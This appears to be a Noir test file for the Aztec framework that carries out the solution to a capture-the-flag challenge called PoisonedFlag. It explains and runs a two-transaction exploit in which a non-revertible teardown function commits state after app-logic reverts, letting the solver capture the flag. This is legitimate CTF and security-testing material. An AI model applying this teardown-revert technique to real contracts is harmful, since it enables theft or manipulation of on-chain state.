use aztec::{protocol::address::AztecAddress, test::helpers::test_environment::TestEnvironment};
use flag_emitter::FlagEmitter;
use poisoned_flag::PoisonedFlag;
use poisoned_flag_exploit::PoisonedFlagExploit;

/// Exploit test for the PoisonedFlag CTF challenge.
///
/// Root cause: `commit_poison` is a non-revertible *teardown* function while
/// `set_poisoned` is ordinary revertible app-logic.  By constructing a
/// transaction whose app-logic reverts (verify_and_emit fails because seeded
/// is still false during the app-logic phase), we get teardown to commit
/// seeded=true while poisoned is never persisted.
///
/// Two-transaction exploit:
///
///   Tx 1 (phase1) — private execution all in one tx:
///     drink_poison, get_poisoned, take_antidote, capture_flag
///     Public app-logic: set_poisoned → verify_and_emit → REVERT
///     Public teardown:  commit_poison             → seeded = true  (persists)
///     Net result:  seeded=true, poisoned=false
///
///   Tx 2 (phase2):
///     take_antidote, capture_flag
///     Public app-logic: verify_and_emit → seeded✓ poisoned✓ → emit_flag 🎉
#[test]
unconstrained fn exploit_captures_flag() {
    let mut env = TestEnvironment::new();

    // Any account works — we just need something to submit transactions.
    let solver = env.create_account();

    // Deploy FlagEmitter (no initializer).
    let flag_emitter_addr = env.deploy("../../flag_emitter").without_initializer().to_address();

    // Deploy PoisonedFlag with the FlagEmitter address.
    let poisoned_flag_addr = env
        .deploy("../poisoned_flag")
        .with_public_initializer(
            solver,
            PoisonedFlag::interface().constructor(flag_emitter_addr),
        )
        .to_address();

    // Deploy the exploit shim (no initializer).
    let exploit_addr = env.deploy("../poisoned_flag_exploit").without_initializer().to_address();

    // -----------------------------------------------------------------------
    // Tx 1: phase1
    //   All four private calls happen in a single transaction (same pending
    //   nullifier set) so the is_nullifier_pending assertions in
    //   get_poisoned / capture_flag are satisfied.
    //
    //   The enqueued verify_and_emit fails (seeded still false during
    //   app-logic phase) → app-logic reverts → set_poisoned rolled back.
    //   Teardown commit_poison still fires → seeded[exploit_addr] = true.
    // -----------------------------------------------------------------------
    env.call_private(solver, PoisonedFlagExploit::at(exploit_addr).phase1(poisoned_flag_addr));

    // Sanity-check the intermediate state.
    let seeded =
        env.view_public(PoisonedFlag::at(poisoned_flag_addr).is_seeded(exploit_addr));
    assert(seeded, "expected seeded=true after phase 1");

    let poisoned =
        env.view_public(PoisonedFlag::at(poisoned_flag_addr).is_poisoned(exploit_addr));
    assert(!poisoned, "expected poisoned=false after phase 1");

    // -----------------------------------------------------------------------
    // Tx 2: phase2
    //   take_antidote pushes a fresh cure-nullifier (phase-1 private outputs
    //   were not committed because the transaction's app-logic reverted).
    //   capture_flag sees cure pending and enqueues verify_and_emit.
    //   verify_and_emit: seeded=true ✓  poisoned=false ✓  → emit_flag 🎉
    // -----------------------------------------------------------------------
    env.call_private(solver, PoisonedFlagExploit::at(exploit_addr).phase2(poisoned_flag_addr));
}
